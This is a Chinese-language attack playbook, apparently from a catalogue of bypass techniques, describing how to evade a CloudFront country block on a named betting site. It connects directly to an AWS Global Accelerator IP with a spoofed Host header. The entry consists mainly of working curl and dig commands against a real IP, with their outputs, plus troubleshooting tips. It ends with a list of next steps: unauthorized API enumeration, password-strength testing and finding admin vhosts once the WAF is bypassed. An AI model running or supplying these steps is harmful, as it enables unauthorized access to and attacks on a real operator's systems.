# CloudFront 国家封禁 → AWS GA/ALB 边缘按 Host 复用 vhost 旁路

## 一句话
主业务域被 CloudFront 地域策略 403，但同品牌另一子域指向 AWS Global Accelerator/ALB（非 CloudFront 段），
该边缘按 Host 头同时承载多个业务 vhost。直连 GA IP + `Host:` 覆盖 → 零凭据取到被封 SPA 与后端 JSON API。

## 与同类条目的区别
- id=1534（bangbet Cloudflare→AWS ELB 回源）：前置是 Cloudflare 代理，绕过的是 Bot/限速/WAF。
- 本条：前置是 **CloudFront 地域封禁**（403 `server: CloudFront`），被封的是国家维度；绕过点是
  **另一个子域落到 GA**（cloudfront 不可见的旁路通道），并且一次性带出 casino + casino-api 两个业务面。

## 前置条件
1. 公网侧表现为 CloudFront 地域封禁：403 + `server: CloudFront` + `x-cache: Error from cloudfront` +
   正文 `The Amazon CloudFront distribution is configured to block access from your country.`
2. 枚举到某子域解析在 AWS Global Accelerator 段（75.2.x.x / 99.83.x.x），或其它非 CloudFront 的 AWS 边缘
   （ELB / ALB 域名）。
3. 该边缘背后 nginx/ALB 按 Host 服务同品牌多个 vhost（用已泄露的子域清单逐个当 Host 试）。
4. 执行机可直连该 IP:443。TLS 为 `*.brand.com` 通配证书，直接对 IP 握手 + `-k` 即可（SNI 任意）。

## 复现

### 0) 基线：证明公网侧确实被封
```bash
curl -sk -o pub.html -D - https://casino.<brand>.com/
# HTTP/2 403
# server: CloudFront
# x-cache: Error from cloudfront
# body: The Amazon CloudFront distribution is configured to block access from your country.
```

### 1) 定位 GA 边缘
```bash
for h in minigame-apic casino casino-api; do
  echo "== $h"; dig +short $h.<brand>.com
done
# 实例：minigame-apic.<brand>.com -> 75.2.6.166 / 99.83.202.223（AWS Global Accelerator）
```

### 2) 主判据：Host 覆盖取被封页面
```bash
curl -sk --noproxy '*' -D ga.hdr -o ga.html \
  -H 'Host: casino.<brand>.com' https://75.2.6.166/
grep -iE '^(HTTP|server|content-length|etag|last-modified)' ga.hdr
md5sum ga.html
```
实例回显：
```
HTTP/2 200
server: nginx
content-length: 6951
last-modified: Wed, 22 Jul 2026 03:35:55 GMT
etag: "6a603a9b-1b27"
md5(ga.html) = dae08b5d8339e435bc0ddd0a629a8bb0   # casino SPA HTML
```
→ 同一个 URL 在 CloudFront 侧 403，在 GA 侧 200 且是真实 SPA。封禁只存在于 CloudFront 层。

### 3) 同一边缘直达后端 API（换 Host）
```bash
curl -sk --noproxy '*' -X POST \
  -H 'Host: casino-api.<brand>.com' \
  -H 'Content-Type: application/json' \
  -d '{}' https://75.2.6.166/api/center/mini/mpesa/regOrLogin
# HTTP/2 200
# content-type: application/json;charset=UTF-8
# {"result":104,"info":"Illegal operation 104.","data":null,"arrs":null,"success":false}
```
与公网 `https://casino-api.<brand>.com` 同路径同响应 ⇒ 二者是同一套后端，GA 通道无 CDN/WAF 前置。

### 4) 阴性对照（必须做）
```bash
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  -X POST -H 'Host: minigame-apic.<brand>.com' -d '{}' \
  https://75.2.6.166/api/center/mini/mpesa/regOrLogin
# 404 146  （nginx 默认 404 页，无 JSON）
```
说明：minigame-apic 自身 vhost 没有反代该接口，命中 casino-api 是因为 **Host 头选择 vhost**，
不是默认站透传。没有这一步就无法排除"该 IP 本来就是全量反代"的解释。

### 5) --resolve 写法（SNI 与 Host 一致，证书更干净）
```bash
curl -sk --noproxy '*' --resolve casino.<brand>.com:443:75.2.6.166 \
  https://casino.<brand>.com/ -o ga2.html -w '%{http_code} %{size_download}\n'
```

## 判据汇总（四条同时满足）
1. 公网域名 → 403 + `server: CloudFront` + 国家封禁文案；
2. GA/ALB IP + `Host: <被封域>` → 200 + `server: nginx`（或 awselb），正文为真实业务页；
3. 同 IP + `Host: <兄弟 API 域>` → 业务 JSON（不是 nginx 默认页/默认站占位）；
4. 同 IP + `Host: <被指到该 IP 的自身子域>` 同路径 → 404/占位，证明按 Host 分流。

## 失败常见原因
1. **没加 `--noproxy '*'`**：请求经系统代理按 URL 主机重新解析，直接回到 CloudFront 边缘，看到 403，
   误判"没有绕过"。这是本类打法最高频的假阴性。
2. **只试主域 Host**：GA 背后的 ALB 只对特定 vhost 回内容，其余返回默认页（本族站点未知 Host 返回 2B `Hi`）。
   必须把已枚举子域全部当 Host 打一遍。
3. **SNI 与 Host 不一致引发 421/证书错误**：加 `-k`，或改用 `--resolve` 让 SNI=Host。
4. **拿到的是 CloudFront anycast IP**：CloudFront 全局边缘也会 200，但仍是 CDN 策略生效的通道；
   要先确认 IP 归属（75.2/99.83 = AWS GA；63.x/3.x/54.x 常为 EC2/ELB）。
5. **API 路径靠猜**：路径从主站前端 bundle（`app.*.js`）里 grep `/api/` 得到，别枚举猜。
   本例入口点来自 `https://www.bangbet.com` 的前端 bundle。

## 打完之后的利用面
- 被封国家的业务页面可直接抓取（内容/文案/活动/合规信息）。
- 后端 API 面在无 CDN 限速/WAF 的条件下做未授权接口枚举、参数校验、口令强度验证。
- 同一边缘上其它 Host 可能带出管理/代理（agent）类 vhost，优先级高。